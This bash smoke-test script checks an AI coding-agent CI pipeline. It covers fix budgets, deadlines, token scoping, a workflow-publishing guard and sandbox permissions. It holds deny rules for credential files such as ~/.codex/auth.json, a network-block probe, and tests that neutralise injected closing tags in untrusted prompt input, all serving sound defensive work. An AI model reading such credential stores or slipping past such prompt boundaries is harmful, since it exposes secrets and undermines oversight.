  if grep -Fq 'fix_budget=3' "$agent_implement_source" &&
     grep -Fq 'fix_attempts=$((fix_attempts + 1))' "$agent_implement_source" &&
     grep -Fq 'git diff-tree -r --name-only' "$agent_implement_source"; then
    pass "チェック修正の予算と変更ファイル一覧を固定する"
  else
    fail "チェック修正の予算と変更ファイル一覧を固定する"
  fi

  fix_budget_fixture="$tmpdir/fix-budget"
  fix_budget_bin="$tmpdir/fix-budget-bin"
  fix_budget_count="$tmpdir/fix-budget-codex-count"
  mkdir -p "$fix_budget_bin" "$fix_budget_fixture/.agent-run"
  printf '0\n' >"$fix_budget_count"
  printf '%s\n' \
    '#!/usr/bin/env bash' \
    'set -euo pipefail' \
    'count_file="${SMOKE_CODEX_COUNT:?}"' \
    'fix_root="${SMOKE_FIX_ROOT:?}"' \
    'count="$(<"$count_file")"' \
    'count=$((count + 1))' \
    'printf '\''%s\n'\'' "$count" >"$count_file"' \
    'printf '\''check fix report %s\n'\'' "$count"' \
    'printf '\''check fix %s\n'\'' "$count" >"$fix_root/fix-$count.txt"' \
    >"$fix_budget_bin/codex"
  chmod +x "$fix_budget_bin/codex"

  fix_budget_repo_ready=false
  if init_fixture_repo "$fix_budget_fixture" &&
     printf 'base\n' >"$fix_budget_fixture/base.txt" &&
     fixture_git -C "$fix_budget_fixture" add base.txt &&
     fixture_git -C "$fix_budget_fixture" -c user.name=smoke -c user.email=smoke@example.invalid \
       commit -qm 'chore: base'; then
    fix_budget_trusted_sha="$(fixture_git -C "$fix_budget_fixture" rev-parse HEAD)"
    mkdir -p "$fix_budget_fixture/.git/info"
    printf '.agent-run/\n' >>"$fix_budget_fixture/.git/info/exclude"
    fix_budget_repo_ready=true
  fi

  if [[ "$fix_budget_repo_ready" == true ]]; then
    run_fix_budget_fixture() {
      local result_status=0
      run_dir="$fix_budget_fixture/.agent-run"
      repo_root="$fix_budget_fixture"
      trusted_default_sha="$fix_budget_trusted_sha"
      checks_timeout=900
      fix_budget=3
      fix_attempts=0
      phase="checks"
      render_prompt() {
        local template="$1" output="$2"
        printf 'codex-check-fix fixture\n' >"$output"
      }
      deadline_allows() { return 0; }
      check_deadline() { :; }
      collect_checks_and_diff() {
        checks_status=1
        printf 'checks failed\n' >"$run_dir/checks.md"
        return 1
      }
      run_logged() {
        local stdout_file="$1" stderr_file="$2"
        shift 2
        mkdir -p "$(dirname "$stdout_file")"
        "$@" >"$stdout_file" 2>"$stderr_file"
      }
      eval "$codex_permission_args_definition"
      eval "$run_codex_definition"
      eval "$record_fix_round_definition"
      eval "$write_checks_status_definition"
      eval "$run_checks_with_fixes_definition"
      if PATH="$fix_budget_bin:$PATH" \
         SMOKE_CODEX_COUNT="$fix_budget_count" \
         SMOKE_FIX_ROOT="$fix_budget_fixture" \
         run_checks_with_fixes 'after implementation'; then
        result_status=0
      else
        result_status=$?
      fi
      printf '%s\n' "$result_status" >"$fix_budget_fixture/.agent-run/result-status.txt"
      printf '%s\n' "$fix_attempts" >"$fix_budget_fixture/.agent-run/fix-attempts.txt"
    }
    fix_budget_status=0
    run_in_fixture_repo "$fix_budget_fixture" run_fix_budget_fixture || fix_budget_status=$?
    fix_budget_calls="$(cat "$fix_budget_count")"
    if [[ "$fix_budget_status" -eq 0 &&
          "$fix_budget_calls" -eq 3 &&
          "$(cat "$fix_budget_fixture/.agent-run/result-status.txt")" -eq 0 &&
          "$(cat "$fix_budget_fixture/.agent-run/fix-attempts.txt")" -eq 3 &&
          -s "$fix_budget_fixture/.agent-run/fix-rounds.md" ]] &&
       grep -Fq 'fix-1.txt' "$fix_budget_fixture/.agent-run/fix-rounds.md" &&
       grep -Fq 'fix-2.txt' "$fix_budget_fixture/.agent-run/fix-rounds.md" &&
       grep -Fq 'fix-3.txt' "$fix_budget_fixture/.agent-run/fix-rounds.md"; then
      pass "チェック失敗の Codex 修正は3回で停止し fix-rounds.md に変更ファイルを記録する"
    else
      fail "チェック失敗の Codex 修正は3回で停止し fix-rounds.md に変更ファイルを記録する"
    fi
  else
    fail "チェック修正予算検証用の fixture リポジトリを作成できない"
  fi
fi

if grep -Fq 'Status: passed (exit 0)' "$agent_implement_source" &&
   grep -Fq 'All checks passed.' "$agent_implement_source" &&
   grep -Fq 'Status: failed (exit ' "$agent_implement_source" &&
   grep -Eq 'Fix attempts:.*of .*used' "$agent_implement_source" &&
   grep -Fq 'timed out after ${checks_timeout}s' "$agent_implement_source" &&
   grep -Fq 'checks-status.txt' "$agent_implement_source"; then
  pass "checks.md は成功・失敗・timeout・修正回数を決まった形式で記録する"
else
  fail "checks.md は成功・失敗・timeout・修正回数を決まった形式で記録する"
fi

run_claude_readonly_definition="$(sed -n '/^run_claude_readonly() {$/,/^}$/p' "$agent_implement_source")"
commit_allowed_tools="$(sed -n '/run_claude_commit -p --output-format text/,/--disallowedTools/p' "$agent_implement_source")"
if ! grep -Fq -- '--permission-mode plan' "$agent_implement_source" &&
   [[ "$run_claude_readonly_definition" == *'--disallowedTools'* &&
      "$run_claude_readonly_definition" != *'--output-format text'* &&
      "$run_claude_readonly_definition" == *'"$@"'* &&
      "$run_claude_readonly_definition" == *'Edit,Write'* &&
      "$run_claude_readonly_definition" == *'Bash(rtk git diff:*)'* &&
      "$run_claude_readonly_definition" == *'Bash(rtk git log:*)'* &&
      "$run_claude_readonly_definition" == *'Bash(git diff --no-index:*)'* &&
      "$run_claude_readonly_definition" == *'Read(//home/node/.codex/**)'* ]] &&
   grep -Fq 'run_claude_readonly --output-format json' "$agent_implement_source" &&
   [[ "$commit_allowed_tools" == *'Bash(rtk git add:*)'* &&
      "$commit_allowed_tools" == *'Bash(rtk git commit:*)'* ]]; then
  pass "Claude の読み取り専用・commit 権限に rtk 経由の Git を含める"
else
  fail "Claude の読み取り専用・commit 権限に rtk 経由の Git を含める"
fi

codex_call_count="$(grep -Fc 'codex exec' "$agent_implement_source" || true)"
run_codex_call_count="$(grep -Fc 'run_codex ' "$agent_implement_source" || true)"
if [[ "$codex_call_count" -eq 1 &&
      "$run_codex_call_count" -eq 5 &&
      "$(grep -Fc 'danger-full-access' "$agent_implement_source" || true)" -eq 0 &&
      "$(grep -Fc 'codex exec --sandbox' "$agent_implement_source" || true)" -eq 0 &&
      "$(grep -Fc 'codex exec -s ' "$agent_implement_source" || true)" -eq 0 ]] &&
   grep -Fq 'codex exec --strict-config' "$agent_implement_source" &&
   grep -Fq 'network={enabled=false}' "$agent_implement_source" &&
   grep -Fq 'deadline_seconds="${AGENT_DEADLINE_SECONDS:-12600}"' "$agent_implement_source" &&
   grep -Fq 'deadline_allows() {' "$agent_implement_source" &&
   grep -Fq 'status" == 124 || "$status" == 137' "$agent_implement_source"; then
  pass "Codex を permission profile・timeout・全体 deadline で制限する"
else
  fail "Codex を permission profile・timeout・全体 deadline で制限する"
fi

codex_permission_args_definition="$(sed -n '/^codex_permission_args() {$/,/^}$/p' "$agent_implement_source")"
run_codex_definition="$(sed -n '/^run_codex() {$/,/^}$/p' "$agent_implement_source")"
probe_codex_sandbox_definition="$(sed -n '/^probe_codex_sandbox() {$/,/^}$/p' "$agent_implement_source")"
if [[ -z "$codex_permission_args_definition" || -z "$run_codex_definition" || -z "$probe_codex_sandbox_definition" ]]; then
  fail "Codex permission profile と sandbox probe 関数を抽出できる"
elif ! eval "$codex_permission_args_definition" || ! eval "$run_codex_definition" || ! eval "$probe_codex_sandbox_definition"; then
  fail "Codex permission profile と sandbox probe 関数を評価できる"
else
  profile_args="$(codex_permission_args ci-review)"
  unsupported_profile_status=0
  codex_permission_args unsupported-profile >/dev/null 2>&1 || unsupported_profile_status=$?
  if [[ "$(wc -l <<<"$profile_args")" -eq 8 &&
        "$profile_args" == *'"~/.codex/auth.json"="deny"'* &&
        "$profile_args" == *'"~/.codex/.env"="deny"'* &&
        "$profile_args" == *'"~/.codex/ipc"="deny"'* &&
        "$profile_args" == *'"~/.codex/app-server-control"="deny"'* &&
        "$profile_args" == *'"~/.codex/app-server-daemon"="deny"'* &&
        "$profile_args" != *'"~/.codex"="deny"'* &&
        "$profile_args" != *'"~/.codex/packages"'* &&
        "$profile_args" != *'"~/.codex/tmp"'* &&
        "$profile_args" != *'"~/.codex/shell_snapshots"'* &&
        "$profile_args" == *'network={enabled=false}'* &&
        "$unsupported_profile_status" -eq 2 ]]; then
    pass "Codex permission profile の引数を固定し未知 profile を拒否する"
  else
    fail "Codex permission profile の引数を固定し未知 profile を拒否する"
  fi

  if grep -Fq 'test -d "$workspace" && test -r "$workspace" || fail_probe workspace_readable' "$agent_implement_source"; then
    pass "Codex review probe は読めない workspace を書込拒否として受け入れない"
  else
    fail "Codex review probe は読めない workspace を書込拒否として受け入れない"
  fi

  if grep -Fq 'curl --noproxy "*" --connect-timeout 5 --max-time 10 --silent' "$agent_implement_source" &&
     grep -Fq 'https://api.github.com/zen && fail_probe network_disabled' "$agent_implement_source"; then
    pass "Codex sandbox probe は firewall が許可する宛先で network を検証する"
  else
    fail "Codex sandbox probe は firewall が許可する宛先で network を検証する"
  fi

  sandbox_mock_fixture="$tmpdir/sandbox-mock-fixture"
  sandbox_mock_calls="$tmpdir/sandbox-mock-calls"
  mkdir -p "$sandbox_mock_fixture"
  : >"$sandbox_mock_calls"
  codex() {
    local arg_index shell_path_index shell_options_index command_option_index program_index
    local shell_program="" probe_path="${@: -1}"
    [[ "$1" == sandbox ]] || return 2
    for ((arg_index = 1; arg_index + 4 <= $#; arg_index++)); do
      shell_path_index=$((arg_index + 1))
      shell_options_index=$((arg_index + 2))
      command_option_index=$((arg_index + 3))
      program_index=$((arg_index + 4))
      if [[ "${!arg_index}" == -- &&
            "${!shell_path_index}" == /bin/sh &&
            "${!shell_options_index}" == -eu &&
            "${!command_option_index}" == -c ]]; then
        shell_program="${!program_index}"
        break
      fi
    done
    [[ -n "$shell_program" ]] || return 2
    /bin/sh -n -c "$shell_program" || return $?
    printf 'called\n' >>"$sandbox_mock_calls"
    : >"$probe_path"
    return "${SANDBOX_MOCK_STATUS:-0}"
  }
  sandbox_mock_failure_status=0
  repo_root="$sandbox_mock_fixture" SANDBOX_MOCK_STATUS=0 \
    probe_codex_sandbox ci-implement || sandbox_mock_failure_status=$?
  if repo_root="$sandbox_mock_fixture" SANDBOX_MOCK_STATUS=17 \
    probe_codex_sandbox ci-implement; then
    sandbox_mock_failure_status=0
  else
    sandbox_mock_failure_status=$?
  fi
  if [[ "$sandbox_mock_failure_status" -eq 17 &&
        "$(wc -l <"$sandbox_mock_calls")" -eq 2 &&
        -z "$(find "$sandbox_mock_fixture" -maxdepth 1 -name 'codex-sandbox-probe-*' -print)" ]]; then
    pass "Codex sandbox probe は成功・失敗後に一時ファイルを削除する"
  else
    fail "Codex sandbox probe は成功・失敗後に一時ファイルを削除する"
  fi

  RANDOM=1234
  sandbox_collision_path="$sandbox_mock_fixture/codex-sandbox-probe-${RANDOM}-${RANDOM}"
  : >"$sandbox_collision_path"
  sandbox_mock_calls_before="$(wc -l <"$sandbox_mock_calls")"
  RANDOM=1234
  sandbox_collision_status=0
  repo_root="$sandbox_mock_fixture" probe_codex_sandbox ci-implement \
    >/dev/null 2>&1 || sandbox_collision_status=$?
  if [[ "$sandbox_collision_status" -eq 2 &&
        -e "$sandbox_collision_path" &&
        "$(wc -l <"$sandbox_mock_calls")" -eq "$sandbox_mock_calls_before" ]]; then
    pass "Codex sandbox probe は既存の一時ファイルを上書き・削除しない"
  else
    fail "Codex sandbox probe は既存の一時ファイルを上書き・削除しない"
  fi
  unset -f codex

  sandbox_fixture="$tmpdir/codex-sandbox-probe"
  # HOME is replaced here, so this cannot test denying the actual Codex binary path.
  # codex sandbox は bwrap で /tmp を隔離用の空 tmpfs に置き換えるため、
  # HOME を /tmp 配下に置くとサンドボックス内から見えなくなり失敗する。
  sandbox_home="$(mktemp -d /var/tmp/codex-sandbox-home.XXXXXXXX)" || {
    fail "Codex sandbox probe 用の一時 HOME を作成できる"
    sandbox_home=""
  }
  if [[ -n "$sandbox_home" ]] &&
     mkdir -p "$sandbox_fixture" "$sandbox_home/.codex/ipc" \
       "$sandbox_home/.codex/app-server-control" "$sandbox_home/.codex/app-server-daemon" &&
     printf 'smoke credential\n' >"$sandbox_home/.codex/auth.json"; then
    sandbox_review_status=0
    sandbox_implement_status=0
    HOME="$sandbox_home" repo_root="$sandbox_fixture" probe_codex_sandbox ci-review \
      >"$tmpdir/codex-sandbox-review.log" 2>"$tmpdir/codex-sandbox-review.err" || sandbox_review_status=$?
    HOME="$sandbox_home" repo_root="$sandbox_fixture" probe_codex_sandbox ci-implement \
      >"$tmpdir/codex-sandbox-implement.log" 2>"$tmpdir/codex-sandbox-implement.err" || sandbox_implement_status=$?
    if [[ "$sandbox_review_status" -eq 0 &&
          "$sandbox_implement_status" -eq 0 &&
          -z "$(find "$sandbox_fixture" -maxdepth 1 -name 'codex-sandbox-probe-*' -print)" ]]; then
      pass "Codex sandbox probe は credential・network・書込権限を実機で検証する"
    elif [[ "${AGENT_SMOKE_REQUIRE_SANDBOX:-0}" == 1 ]]; then
      for sandbox_profile in review implement; do
        sandbox_log="$tmpdir/codex-sandbox-${sandbox_profile}.log"
        sandbox_error="$tmpdir/codex-sandbox-${sandbox_profile}.err"
        sandbox_profile_status_var="sandbox_${sandbox_profile}_status"
        printf 'Codex sandbox probe %s exit status: %s\n' \
          "$sandbox_profile" "${!sandbox_profile_status_var}" >&2
        for sandbox_output in "$sandbox_log" "$sandbox_error"; do
          printf '%s:\n' "$sandbox_output" >&2
          cat -- "$sandbox_output" >&2
        done
      done
      fail "Codex sandbox probe は CI で SKIP せず成功する"
    else
      echo "  SKIP: Codex sandbox probe is unavailable in this environment" >&2
    fi
  elif [[ -n "$sandbox_home" ]]; then
    fail "Codex sandbox probe 用の HOME に credential fixture を作成できる"
  fi
fi

preflight_line="$(grep -n -m1 '^phase="Codex sandbox preflight"$' "$agent_implement_source" | cut -d: -f1)"
planning_line="$(grep -n -m1 '^phase="Claude implementation planning"$' "$agent_implement_source" | cut -d: -f1)"
if [[ -n "$preflight_line" && -n "$planning_line" && "$preflight_line" -lt "$planning_line" ]]; then
  pass "Codex sandbox preflight は Claude planning より前に実行する"
else
  fail "Codex sandbox preflight は Claude planning より前に実行する"
fi

if grep -Fq 'stop_run() {' "$agent_implement_source" &&
   grep -Fq 'No implementation changes exist relative to the trusted default.' "$agent_implement_source"; then
  pass "無変更の実装は差分の有無だけで no-op として停止する"
else
  fail "無変更の実装は差分の有無だけで no-op として停止する"
fi

stop_run_definition="$(sed -n '/^stop_run() {$/,/^}$/p' "$agent_implement_source")"
no_change_branch="$(sed -n '/^implementation_status=/,/^run_checks_with_fixes/p' "$agent_implement_source")"
if [[ -z "$stop_run_definition" ]]; then
  fail "no-op 停止関数を抽出できない"
else
  no_change_fixture="$tmpdir/no-change-stop"
  no_change_definition="$tmpdir/stop-run-definition.sh"
  mkdir -p "$no_change_fixture/.agent-run"
  printf '%s\n' "$stop_run_definition" >"$no_change_definition"
  bash -c '
    set -euo pipefail
    run_dir="$1/.agent-run"
    phase="Codex implementation"
    render_fenced_text() { :; }
    source "$2"
    stop_run "No implementation changes exist relative to the trusted default." ""
  ' bash "$no_change_fixture" "$no_change_definition"
  no_change_status=$?
  if [[ "$no_change_status" -eq 0 &&
        -s "$no_change_fixture/.agent-run/stopped.md" &&
        ! -e "$no_change_fixture/.agent-run/failure.md" ]] &&
     grep -Fq 'without publishing' "$no_change_fixture/.agent-run/stopped.md" &&
     [[ "$(grep -Fc 'stop_run' <<<"$no_change_branch")" -ge 1 ]]; then
    pass "空差分は marker の有無を問わず成功扱いで停止する"
  else
    fail "空差分は marker の有無を問わず成功扱いで停止する"
  fi

  stderr_fixture="$tmpdir/stop-run-stderr"
  mkdir -p "$stderr_fixture/.agent-run"
  printf 'ERROR: token expired\n' >"$stderr_fixture/.agent-run/current.err"
  stderr_output="$(bash -c '
    set -euo pipefail
    run_dir="$1/.agent-run"
    phase="Codex implementation"
    render_fenced_text() { :; }
    source "$2"
    stop_run "Codex implementation failed (exit 1); no pull request was created." ""
  ' bash "$stderr_fixture" "$no_change_definition" 2>&1 1>/dev/null)"
  if [[ "$stderr_output" == *'token expired'* ]] &&
     ! grep -Fq 'token expired' "$stderr_fixture/.agent-run/stopped.md"; then
    pass "stop_run は直近フェーズの stderr を Actions ログへ出し、コメントには含めない"
  else
    fail "stop_run は直近フェーズの stderr を Actions ログへ出し、コメントには含めない"
  fi
fi

fix_template="$REPO_ROOT/.github/agent-prompts/codex-implementation-fix.md"
if [[ -f "$fix_template" ]] &&
   grep -Fq '{{ISSUE}}' "$fix_template" &&
   grep -Fq '{{PLAN}}' "$fix_template" &&
   grep -Fq '{{REVIEW}}' "$fix_template" &&
   grep -Fq '{{BASE_SHA}}' "$fix_template"; then
  pass "Codex 修正テンプレートに ISSUE / PLAN / REVIEW / BASE_SHA を含める"
else
  fail "Codex 修正テンプレートに ISSUE / PLAN / REVIEW / BASE_SHA を含める"
fi

write_schema_definition="$(sed -n '/^write_schema() {$/,/^}$/p' "$agent_implement_source")"
if [[ -z "$write_schema_definition" ]]; then
  fail "write_schema 関数を抽出できない"
else
  schema_fixture="$tmpdir/review-schema.json"
  eval "$write_schema_definition"
  if write_schema "$schema_fixture" '["PASS","FAIL"]' &&
     jq -e '
       .properties.verdict.enum == ["PASS", "FAIL"] and
       .properties.findings.type == "string" and
       (.required | sort) == ["findings", "verdict"] and
       .additionalProperties == false
     ' "$schema_fixture" >/dev/null; then
    pass "レビュー schema は verdict/findings を必須にし enum と追加プロパティを固定する"
  else
    fail "レビュー schema は verdict/findings を必須にし enum と追加プロパティを固定する"
  fi
fi

plan_review_flow="$(sed -n '/phase="Claude implementation planning"/,/phase="Codex implementation"/p' "$agent_implement_source")"
if [[ "$plan_review_flow" == *'SKIPPED'* &&
      "$plan_review_flow" == *'cp "$run_dir/plan.md" "$run_dir/final-plan.md"'* ]]; then
  pass "計画レビューが SKIPPED のとき元の plan.md を final-plan.md として使う"
else
  fail "計画レビューが SKIPPED のとき元の plan.md を final-plan.md として使う"
fi

plan_review_fixture="$tmpdir/plan-review-skipped"
mkdir -p "$plan_review_fixture"
printf 'original plan\n' >"$plan_review_fixture/plan.md"
plan_review_verdict=SKIPPED
if [[ "$plan_review_verdict" == REVISE ]]; then
  printf 'revised plan\n' >"$plan_review_fixture/final-plan.md"
else
  cp "$plan_review_fixture/plan.md" "$plan_review_fixture/final-plan.md"
fi
if cmp -s "$plan_review_fixture/plan.md" "$plan_review_fixture/final-plan.md"; then
  pass "SKIPPED 計画レビューの fixture は plan.md を変更せず続行する"
else
  fail "SKIPPED 計画レビューの fixture は plan.md を変更せず続行する"
fi

plan_failure_flow="$(sed -n '/phase="Claude implementation planning"/,/phase="Codex plan review"/p' "$agent_implement_source")"
if [[ "$plan_failure_flow" == *'if ! run_logged'* &&
      "$plan_failure_flow" == *'plan.md'* &&
      "$plan_failure_flow" == *'Codex plan review'* ]]; then
  pass "Claude 計画失敗時も plan.md を作り計画レビューへ続行する"
else
  fail "Claude 計画失敗時も plan.md を作り計画レビューへ続行する"
fi

deadline_allows_definition="$(sed -n '/^deadline_allows() {$/,/^}$/p' "$agent_implement_source")"
if [[ -z "$deadline_allows_definition" ]]; then
  fail "deadline_allows 関数を抽出できない"
else
  deadline_fixture="$tmpdir/deadline-skip"
  mkdir -p "$deadline_fixture"
  deadline_skip_file="$deadline_fixture/skipped-phases.md"
  (
    set -u
    SECONDS=100
    run_start_time=100
    deadline_seconds=900
    record_skip() { printf '%s\n' "$1" >>"$deadline_skip_file"; }
    phase="Claude final planning"
    eval "$deadline_allows_definition"
    if deadline_allows 899 && ! deadline_allows 901; then
      true
    else
      exit 1
    fi
    if deadline_allows 901; then
      exit 1
    else
      record_skip "$phase: deadline budget is insufficient"
    fi
  )
  deadline_status=$?
  if [[ "$deadline_status" -eq 0 &&
        -s "$deadline_fixture/skipped-phases.md" ]] &&
     grep -Fq 'Claude final planning' "$deadline_fixture/skipped-phases.md"; then
    pass "deadline 不足時はフェーズ省略を記録する"
  else
    fail "deadline 不足時はフェーズ省略を記録する"
  fi
fi

# GitHub Appのインストールは非公開APM依存を使えるよう、hiroya232配下の全リポジトリを対象にし得る。
# その読み取り専用のライフサイクルトークンを、agent-kitなど特定リポジトリの一覧へ再び限定してはならない。
# agent-implement.yml と claude.yml の両方が同じ apm-token ステップを持つため、検証を共通化する。
assert_apm_token_not_repo_scoped() {
  local label="$1" source="$2"
  local block
  block="$(sed -n '/id: apm-token/,/^[[:space:]]*permission-metadata: read/p' "$source")"
  if [[ -n "$block" && "$block" != *"repositories:"* ]]; then
    pass "$label"
  else
    fail "$label"
  fi
}
assert_apm_token_not_repo_scoped "APM 用の read-only App token は特定リポジトリに限定しない" "$workflow_source"

# 書き込み可能なtokenは、実行を開始したリポジトリだけに限定したままにする。
# token action は固定コミットを直接参照し、checkout 前・workspace-write 後にも安全に実行する。
# app-token と publisher-app-token は with: をYAMLアンカーで共通化し得るため、
# 行の隣接ではなくstep構造(id)から値を照合する。
if yq -e '
    [.jobs[].steps[]? | select(.id == "app-token" or .id == "publisher-app-token")] as $steps
    | ($steps | length) == 2
      and all($steps[];
          .uses == "actions/create-github-app-token@bcd2ba49218906704ab6c1aa796996da409d3eb1"
          and .with.repositories == "${{ github.event.repository.name }}")
  ' "$workflow_source" >/dev/null 2>&1; then
  pass "更新用 App token は実行元リポジトリに限定する"
else
  fail "更新用 App token は実行元リポジトリに限定する"
fi

if grep -Fq 'AGENT_OWNER: hiroya232' "$workflow_source" &&
   yq -e '
    [.jobs[].steps[]? | select(.id == "apm-token")] as $steps
    | ($steps | length) == 1 and $steps[0].with.owner == "${{ env.AGENT_OWNER }}"
  ' "$workflow_source" >/dev/null 2>&1; then
  pass "APM App token は依存リポジトリの所有者を使う"
else
  fail "APM App token は依存リポジトリの所有者を使う"
fi

if grep -Fq 'git rebase "$trusted_default_sha"' "$prepare_branch_source"; then
  pass "既存の Issue ブランチを trusted default にrebaseする"
else
  fail "既存の Issue ブランチを trusted default にrebaseする"
fi

if yq -e '
    ([.jobs.publish.steps[]? | select(.id == "publisher-app-token")] | length) == 1
      and ([.jobs.implement.steps[]? | select(.id == "publisher-app-token")] | length) == 0
  ' "$workflow_source" >/dev/null 2>&1; then
  pass "publisher-app-tokenの発行はpublishジョブに属し、implementジョブの成功結果に影響しない"
else
  fail "publisher-app-tokenの発行はpublishジョブに属し、implementジョブの成功結果に影響しない"
fi

if grep -Fq 'timeout-minutes: 240' "$workflow_source"; then
  pass "最大3回の checks 実行にジョブの timeout headroom を確保する"
else
  fail "最大3回の checks 実行にジョブの timeout headroom を確保する"
fi

preflight_token_block="$(sed -n '/id: preflight-token/,/^[[:space:]]*permission-metadata: read/p' "$workflow_source")"
# workflows: write は5箇所のトークン発行のどこにも与えない。行の隣接ではなく
# ファイル全体への不在を確認することで、切り出し・共通化後も同じ意味を保つ。
if grep -Fq 'needs: preflight' "$workflow_source" &&
   grep -Fq "if: needs.preflight.outputs.proceed == 'true'" "$workflow_source" &&
   grep -Eq 'gh issue view.*--json state' "$workflow_source" &&
   grep -Fq -- '--state merged' "$workflow_source" &&
   [[ "$preflight_token_block" == *'permission-issues: write'* &&
      "$preflight_token_block" == *'permission-pull-requests: read'* ]] &&
   ! grep -Fq 'permission-workflows' "$workflow_source"; then
  pass "生成された workflow を公開しないため App token に workflow 書き込み権限を与えない"
else
  fail "生成された workflow を公開しないため App token に workflow 書き込み権限を与えない"
fi

publish_workflow_guard_definition="$(sed -n '/^reject_generated_workflows() {$/,/^}$/p' "$commit_push_source")"
if [[ "$publish_workflow_guard_definition" == *'git diff --name-only "$TRUSTED_DEFAULT_SHA" -- .github/workflows'* &&
      "$publish_workflow_guard_definition" == *'git ls-files --others --exclude-standard -- .github/workflows'* &&
      "$publish_workflow_guard_definition" == *'No commit or push was performed.'* ]] &&
   awk '
     /^git reset --quiet -- \.$/ { reset_line = NR }
     /^reject_generated_workflows$/ { guard_line = NR }
     /^git add -A/ { add_line = NR }
     /^git -c core\.hooksPath=\/dev\/null push / { push_line = NR }
     END { exit !(reset_line && guard_line && add_line && push_line &&
                  reset_line < guard_line && guard_line < add_line && add_line < push_line) }
   ' "$commit_push_source"; then
  pass "生成された workflow は stage・push 前に検出して公開を停止する"
else
  fail "生成された workflow は stage・push 前に検出して公開を停止する"
fi

if [[ -n "$publish_workflow_guard_definition" ]]; then
  workflow_guard_fixture="$tmpdir/publish-workflow-guard"
  if init_fixture_repo "$workflow_guard_fixture" &&
     printf 'trusted base\n' >"$workflow_guard_fixture/source.txt" &&
     fixture_git -C "$workflow_guard_fixture" add source.txt &&
     fixture_git -C "$workflow_guard_fixture" -c user.name=smoke -c user.email=smoke@example.invalid commit -qm 'chore: base'; then
    trusted_default_sha="$(fixture_git -C "$workflow_guard_fixture" rev-parse HEAD)"
    mkdir -p "$workflow_guard_fixture/.github/workflows"
    printf 'name: committed workflow\n' >"$workflow_guard_fixture/.github/workflows/committed.yml"
    fixture_git -C "$workflow_guard_fixture" add .github/workflows/committed.yml &&
      fixture_git -C "$workflow_guard_fixture" -c user.name=smoke -c user.email=smoke@example.invalid commit -qm 'test: generated workflow'
    printf 'name: untracked workflow\n' >"$workflow_guard_fixture/.github/workflows/untracked.yml"

    foreign_git_fixture="$tmpdir/foreign-git-environment"
    if ! init_fixture_repo "$foreign_git_fixture" ||
       ! printf 'foreign base\n' >"$foreign_git_fixture/foreign.txt" ||
       ! fixture_git -C "$foreign_git_fixture" add foreign.txt ||
       ! fixture_git -C "$foreign_git_fixture" -c user.name=smoke -c user.email=smoke@example.invalid commit -qm 'chore: foreign base'; then
      fail "外部 Git 環境の検証用 fixture リポジトリを作成できない"
    else
      foreign_index="$foreign_git_fixture/.git/index"
      foreign_index_before="$(cksum "$foreign_index")"

      run_workflow_guard_fixture() {
        local definition="$1" trusted_default_sha="$2"
        run_dir=.agent-run
        TRUSTED_DEFAULT_SHA="$trusted_default_sha"
        GITHUB_OUTPUT="$(mktemp)"
        record_push_state() { :; }
        eval "$definition"
        reject_generated_workflows
      }

      workflow_guard_status=0
      GIT_DIR="$foreign_git_fixture/.git" \
        GIT_WORK_TREE="$foreign_git_fixture" \
        GIT_INDEX_FILE="$foreign_index" \
        run_in_fixture_repo "$workflow_guard_fixture" run_workflow_guard_fixture \
          "$publish_workflow_guard_definition" "$trusted_default_sha" || workflow_guard_status=$?
      if [[ "$workflow_guard_status" -eq 0 &&
            -s "$workflow_guard_fixture/.agent-run/stopped.md" ]] &&
         grep -Fq 'committed.yml' "$workflow_guard_fixture/.agent-run/stopped.md" &&
         grep -Fq 'untracked.yml' "$workflow_guard_fixture/.agent-run/stopped.md" &&
         fixture_git -C "$workflow_guard_fixture" diff --cached --quiet &&
         [[ "$(cksum "$foreign_index")" == "$foreign_index_before" ]]; then
        pass "外部 Git 環境を継承しても fixture 内で workflow 公開を停止し外部 index を変更しない"
      else
        fail "外部 Git 環境を継承しても fixture 内で workflow 公開を停止し外部 index を変更しない"
      fi
    fi
  else
    fail "workflow 公開停止検証用の fixture リポジトリを作成できない"
  fi
fi

render_prompt_definition="$(sed -n '/^render_prompt() {$/,/^}$/p' "$agent_implement_source")"
if [ -z "$render_prompt_definition" ]; then
  fail "render_prompt 関数を抽出できない"
elif ! eval "$render_prompt_definition"; then
  fail "render_prompt 関数を評価できない"
else
  # trusted checks は git archive したコピー（.git 無し）から走るため、
  # 検証用のリポジトリを tmpdir に作り、実行環境の checkout に依存しない。
  fixture_repo="$tmpdir/render-prompt-repo"
  review_template=.github/agent-prompts/claude-implementation-review.md
  check_fix_template=.github/agent-prompts/codex-check-fix.md
  mkdir -p "$fixture_repo/$(dirname "$review_template")"
  if cp "$REPO_ROOT/$review_template" "$fixture_repo/$review_template" &&
     cp "$REPO_ROOT/$check_fix_template" "$fixture_repo/$check_fix_template" &&
     init_fixture_repo "$fixture_repo" &&
     fixture_git -C "$fixture_repo" add "$review_template" "$check_fix_template" &&
     fixture_git -C "$fixture_repo" -c user.name=smoke -c user.email=smoke@example.invalid commit -q -m fixture &&
     trusted_default_sha="$(fixture_git -C "$fixture_repo" rev-parse HEAD)"; then
    prompt_templates=(
      "$review_template"
      "$check_fix_template"
      "$check_fix_template"
    )
    prompt_markers=(ISSUE PLAN CHECKS)
    prompt_closings=('</untrusted-issue>' '</untrusted-final-plan>' '</untrusted-check-results>')
    prompt_escaped_closings=('<\/untrusted-issue>' '<\/untrusted-final-plan>' '<\/untrusted-check-results>')
    prompt_labels=(
      "review prompt の終了マーカーを名前付きで無害化する"
      "check-fix prompt の plan 終了マーカーを無害化する"
      "check-fix prompt の checks 終了マーカーを無害化する"
    )
    for fixture_index in "${!prompt_templates[@]}"; do
      untrusted_file="$tmpdir/untrusted-prompt-$fixture_index"
      rendered_prompt="$tmpdir/rendered-prompt-$fixture_index"
      printf 'SMOKE_SENTINEL\n%s\n' "${prompt_closings[$fixture_index]}" >"$untrusted_file"
      if run_in_fixture_repo "$fixture_repo" render_prompt \
          "${prompt_templates[$fixture_index]}" "$rendered_prompt" \
          "${prompt_markers[$fixture_index]}=$untrusted_file" &&
         grep -Fq 'SMOKE_SENTINEL' "$rendered_prompt" &&
         grep -Fq "${prompt_escaped_closings[$fixture_index]}" "$rendered_prompt"; then
        raw_closing_count="$(grep -Fc "${prompt_closings[$fixture_index]}" "$rendered_prompt" || true)"
        if [[ "$raw_closing_count" -eq 1 ]]; then
          pass "${prompt_labels[$fixture_index]}"
        else
          fail "${prompt_labels[$fixture_index]}"
        fi
      else
        fail "${prompt_labels[$fixture_index]}"
      fi
    done
  else
    fail "render_prompt 検証用の fixture リポジトリを作成できない"
  fi
fi

